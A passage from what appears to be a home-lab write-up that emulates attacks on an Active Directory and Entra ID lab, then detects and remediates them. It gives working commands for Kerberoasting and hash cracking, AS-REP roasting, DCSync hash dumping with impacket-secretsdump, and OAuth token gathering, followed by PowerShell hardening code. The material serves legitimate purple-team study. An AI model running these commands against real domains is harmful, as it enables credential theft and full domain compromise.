### Step 1: Start BloodHound CE & Collect "BEFORE" Attack Graphs (`KALI01`)

Start BloodHound Community Edition on `KALI01`:

```bash
mkdir -p ~/bloodhound && cd ~/bloodhound
curl -L https://ghst.ly/getbhce -o docker-compose.yml
docker compose up -d
```

Open `http://localhost:8080` (get the initial admin password from `docker compose logs`) and collect both on-premises AD and Entra ID data:

```bash
pip install bloodhound-ce

bloodhound-ce-python -c All -u 'svc_sql' -p 'Password123!' -d corp.local -dc ws01.corp.local -ns 192.168.56.10 --zip

azurehound list --tenant "<your-tenant-id>.onmicrosoft.com" -u "admin@<your-tenant>.onmicrosoft.com" -p "<YourPassword>" --json azurehound_before.json
```

Upload both JSON datasets into BloodHound CE, run **Shortest Paths to Domain Admins**, and capture the **BEFORE** graph showing `it_backup` -> `corp.local` via DCSync.

![Proof - BloodHound BEFORE Hardening](Images/bloodhound-before.jpg)

---

### Step 2: Execute Adversary Emulation (`KALI01` -> `DC01` / Entra ID)

#### 1. Kerberoasting (`T1558.003`)

```bash
impacket-GetUserSPNs corp.local/svc_sql:Password123! -dc-ip 192.168.56.10 -request -outputfile kerberoast_hashes.txt
hashcat -m 13100 kerberoast_hashes.txt /usr/share/wordlists/rockyou.txt
```

_Verification:_ `DC01` Event Viewer logs **Event ID 4769** with `TicketEncryptionType: 0x17`.

![Proof - Kerberoasting and Event 4769](Images/kerberoasting-proof.jpg)

---

#### 2. AS-REP Roasting (`T1558.004`)

```bash
printf "svc_legacy\nsvc_sql\nit_backup\n" > users.txt
impacket-GetNPUsers corp.local/ -usersfile users.txt -no-pass -dc-ip 192.168.56.10 -format john -outputfile asrep_hashes.txt
```

_Verification:_ `DC01` Event Viewer logs **Event ID 4768** with `PreAuthType: 0`.

![Proof - AS-REP Roasting and Event 4768](Images/asrep-roasting-proof.jpg)

---

#### 3. DCSync (`T1003.006`)

```bash
impacket-secretsdump corp.local/it_backup:BackupAdmin2024!@192.168.56.10 -just-dc-ntlm
```

_Verification:_ `DC01` Event Viewer logs **Event ID 4662** with `AccessMask: 0x100` and replication GUIDs.

![Proof - DCSync and Event 4662](Images/dcsync-proof.jpg)

---

#### 4. OAuth / Service Principal Abuse (`T1098.001`, `T1550.001`)

```bash
pip install roadrecon roadtx
roadtx gettokens --username "admin@<your-tenant>.onmicrosoft.com"
roadrecon gather
```

Add a test client secret to a non-prod App Registration in Entra ID to generate `AuditLogs` telemetry (`Update application – Certificates and secrets management`).

![Proof - OAuth Abuse and Entra AuditLogs](Images/oauth-abuse-proof.png)

---

### Step 3: Enforce Hardening & Capture "AFTER" Graph

1. Link **`GPO-Tier0-2-Isolation`**, **`GPO-SMB-Signing`**, and **`GPO-LDAP-Signing-ChannelBinding`** in `gpmc.msc` and run `gpupdate /force` on `DC01` and `WS01`.
2. Remediate the 3 vulnerable accounts by running the following in Administrator PowerShell on `DC01` (enforces `AES128`/`AES256` on `svc_sql`, enables Pre-Auth on `svc_legacy`, and revokes DCSync rights from `it_backup`):

```powershell
Import-Module ActiveDirectory

# 1. Remediate svc_sql (AES-only encryption + strong random 32-char password)
$rngChars = -join ((33..126) | Get-Random -Count 32 | ForEach-Object { [char]$_ })
$newPass = ConvertTo-SecureString $rngChars -AsPlainText -Force
Set-ADAccountPassword -Identity "svc_sql" -Reset -NewPassword $newPass
Set-ADUser -Identity "svc_sql" -KerberosEncryptionType AES128, AES256
Write-Host "[+] svc_sql hardened: AES128/AES256 enforced and password rotated." -ForegroundColor Green

# 2. Remediate svc_legacy (Enable Kerberos Pre-Authentication)
Set-ADAccountControl -Identity "svc_legacy" -DoesNotRequirePreAuth $false
Write-Host "[+] svc_legacy hardened: Kerberos Pre-Authentication re-enabled." -ForegroundColor Green

# 3. Remediate it_backup (Revoke DCSync replication rights from domain root)
$domainDN = (Get-ADDomain).DistinguishedName
$adPath = "AD:$domainDN"
$acl = Get-Acl -Path $adPath
$sid = (Get-ADUser -Identity "it_backup").SID

$replicationGuids = @(
    [GUID]"1131f6aa-9c07-11d1-f79f-00c04fc2dcd2",
    [GUID]"1131f6ad-9c07-11d1-f79f-00c04fc2dcd2"
)

foreach ($rule in @($acl.Access)) {
    if ($rule.IdentityReference.Translate([System.Security.Principal.SecurityIdentifier]) -eq $sid -and
        $replicationGuids -contains $rule.ObjectType) {
        $acl.RemoveAccessRule($rule) | Out-Null
    }
}

Set-Acl -Path $adPath -AclObject $acl
Write-Host "[+] it_backup hardened: DCSync replication ACLs revoked." -ForegroundColor Green
```
3. Re-run `bloodhound-python` from `KALI01` and verify **0 paths** to Domain Admin.

![Proof - BloodHound AFTER Hardening](Images/bloodhound-after.jpg)
